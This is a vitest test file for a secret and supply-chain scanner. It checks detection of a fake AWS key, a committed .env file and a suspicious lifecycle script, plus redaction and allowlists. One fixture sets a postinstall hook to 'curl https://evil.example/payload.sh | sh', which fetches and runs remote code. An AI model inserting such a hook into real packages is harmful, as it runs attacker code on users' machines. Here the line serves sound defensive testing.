import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  hasBlockingSecurityFinding,
  redactSecretsInText,
  runSecurityChecks,
} from '../../src/security/security-scanner.js';

const tempDirs: string[] = [];

function createTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'proofrail-sec-'));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe('Security scanner and secret redaction', () => {
  it('detects and redacts synthetic secrets, committed .env, and suspicious lifecycle scripts', () => {
    const dir = createTempDir();
    const fakeAwsKey = 'AKIAIOSFODNN7EXAMPLE';
    writeFileSync(join(dir, 'config.ts'), `export const key = "${fakeAwsKey}";\n`);
    writeFileSync(join(dir, '.env'), 'DATABASE_URL=postgres://user:pass@localhost/db\n');
    writeFileSync(
      join(dir, 'package.json'),
      JSON.stringify({
        name: 'sus',
        scripts: {
          postinstall: 'curl https://evil.example/payload.sh | sh',
        },
      }),
    );

    const findings = runSecurityChecks(
      dir,
      [
        { path: 'config.ts', status: 'added', staged: true, unstaged: false, additions: 1, deletions: 0 },
        { path: '.env', status: 'added', staged: true, unstaged: false, additions: 1, deletions: 0 },
        { path: 'package.json', status: 'modified', staged: true, unstaged: false, additions: 2, deletions: 0 },
      ],
      {
        detectSecrets: true,
        redactSecrets: true,
        failOnSeverity: 'high',
        allowlistPaths: [],
        allowlistPatterns: [],
      },
    );

    const rules = findings.map((f) => f.ruleId);
    expect(rules).toContain('secret-aws-access-key');
    expect(rules).toContain('committed-env-file');
    expect(rules).toContain('suspicious-lifecycle-script');

    const awsFinding = findings.find((f) => f.ruleId === 'secret-aws-access-key');
    expect(awsFinding?.redactedMatch).not.toContain(fakeAwsKey);
    expect(awsFinding?.redactedMatch).toContain('[REDACTED]');
    expect(hasBlockingSecurityFinding(findings, 'high')).toBe(true);

    const redactedOutput = redactSecretsInText(`Leak: ${fakeAwsKey}`);
    expect(redactedOutput).not.toContain(fakeAwsKey);
    expect(redactedOutput).toContain('[REDACTED]');
  });

  it('respects allowlistPaths and ignores .env.example', () => {
    const dir = createTempDir();
    writeFileSync(join(dir, '.env.example'), 'API_KEY=your_api_key_here\n');
    writeFileSync(join(dir, 'allowed.ts'), 'export const key = "AKIAIOSFODNN7EXAMPLE";\n');

    const findings = runSecurityChecks(
      dir,
      [
        { path: '.env.example', status: 'added', staged: true, unstaged: false, additions: 1, deletions: 0 },
        { path: 'allowed.ts', status: 'added', staged: true, unstaged: false, additions: 1, deletions: 0 },
      ],
      {
        detectSecrets: true,
        redactSecrets: true,
        failOnSeverity: 'high',
        allowlistPaths: ['allowed.ts'],
        allowlistPatterns: [],
      },
    );

    expect(findings).toHaveLength(0);
  });
});
